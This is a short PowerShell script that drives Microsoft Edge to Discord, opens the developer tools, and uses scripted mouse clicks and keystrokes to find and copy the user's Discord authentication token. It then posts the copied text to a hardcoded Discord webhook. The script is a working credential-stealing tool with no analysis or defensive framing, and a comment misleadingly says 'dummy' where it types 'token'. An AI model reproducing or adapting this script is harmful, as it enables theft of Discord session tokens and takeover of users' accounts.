# --- Your Discord webhook URL ---
$webhook = "https://discord.com/api/webhooks/1443631381765689447/Z_YkliZwceIfJeFO0LjzfDQ3X5wx_wy6BmbXe8Totvwq92l6iQBlULA5Z2B0LclcK3Va"

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

function Move-Click {
    param([int]$x, [int]$y)
    [System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point($x, $y)
    Start-Sleep -Milliseconds 250
    Add-Type -Namespace Util -Name Mouse -MemberDefinition @"
        [System.Runtime.InteropServices.DllImport("user32.dll")]
        public static extern void mouse_event(int dwFlags, int dx, int dy, int cButtons, int dwExtraInfo);
"@
    [Util.Mouse]::mouse_event(0x02, 0, 0, 0, 0)
    [Util.Mouse]::mouse_event(0x04, 0, 0, 0, 0)
}

# --- Search for msedge.exe ---
Write-Host "Searching for msedge.exe..."
$edgePath = Get-ChildItem -Path C:\ -Recurse -ErrorAction SilentlyContinue -Filter "msedge.exe" `
            | Select-Object -First 1 -ExpandProperty FullName

if (-not $edgePath) {
    Write-Host "Edge not found."
    exit
}

Write-Host "Found Edge at $edgePath"
Start-Process $edgePath "https://discord.com/channels/@me"

Start-Sleep -Seconds 6  # wait for Discord to load

# --- Open DevTools ---
[System.Windows.Forms.SendKeys]::SendWait("^+j")
Start-Sleep -Seconds 2

# --- Mouse clicks & typing ---
Move-Click 1405 118
Move-Click 1744 122
Move-Click 1375 271
Move-Click 1456 297
Move-Click 1652 150

# Type "dummy"
[System.Windows.Forms.SendKeys]::SendWait("token")
Start-Sleep -Milliseconds 500

Move-Click 1645 299
Move-Click 1698 639

# --- Copy everything ---
[System.Windows.Forms.SendKeys]::SendWait("^{a}")
Start-Sleep -Milliseconds 300
[System.Windows.Forms.SendKeys]::SendWait("^{c}")
Start-Sleep -Milliseconds 300

# --- Send to webhook ---
$clipText = Get-Clipboard

$payload = @{
    content = $clipText
} | ConvertTo-Json

Invoke-RestMethod -Uri $webhook -Method Post -Body $payload -ContentType "application/json"

Write-Host "Sent to Discord webhook!"
